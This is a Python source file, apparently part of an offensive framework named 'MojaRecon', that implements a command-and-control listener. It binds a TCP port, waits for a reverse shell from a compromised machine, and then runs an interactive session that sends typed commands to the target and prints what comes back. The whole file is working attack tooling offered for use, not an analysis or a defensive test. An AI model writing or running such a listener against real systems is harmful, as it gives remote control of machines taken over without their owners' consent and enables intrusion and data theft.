import socket
from colorama import Fore, Style

def start_listener(port):
    try:
        port = int(port)
    except ValueError:
        return [Fore.RED + "[!] Invalid port number.\n"]

    print(Fore.CYAN + f"\n[*] Starting MojaRecon C2 Listener on 0.0.0.0:{port}")
    
    # Initialize the TCP socket
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # Allow port reuse to prevent "Address already in use" errors
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    
    try:
        s.bind(('0.0.0.0', port))
        s.listen(1)
        print(Fore.YELLOW + f"[*] Listening for incoming reverse shells... (Press Ctrl+C to abort)")
        
        # This will block and wait for a target to connect back to us
        conn, addr = s.accept()
        print(Fore.RED + Style.BRIGHT + f"\n[!] C2 CONNECTION ESTABLISHED FROM {addr[0]}:{addr[1]}")
        print(Fore.CYAN + "[*] Entering interactive session. Type 'exit' to drop the connection.\n")
        
        while True:
            # The interactive C2 prompt
            command = input(Fore.RED + Style.BRIGHT + f"c2_session" + Fore.WHITE + "@" + Fore.RED + f"{addr[0]} > " + Fore.WHITE)
            
            if command.strip().lower() == 'exit':
                conn.send(b'exit\n')
                break
            if command.strip() == '':
                continue
                
            # Send the command to the compromised target
            conn.send((command + '\n').encode('utf-8'))
            
            # Receive the output back (buffer size 4096 bytes)
            # errors='ignore' ensures weird terminal bytes don't crash our shell
            response = conn.recv(4096).decode('utf-8', errors='ignore')
            print(Fore.GREEN + response, end="")
            
    except KeyboardInterrupt:
        print(Fore.YELLOW + "\n[*] Listener cancelled by user.")
    except Exception as e:
        print(Fore.RED + f"\n[!] C2 Engine error: {e}")
    finally:
        s.close()
        
    return [Fore.CYAN + "\n[*] C2 Session terminated. Returning to main framework.\n"]

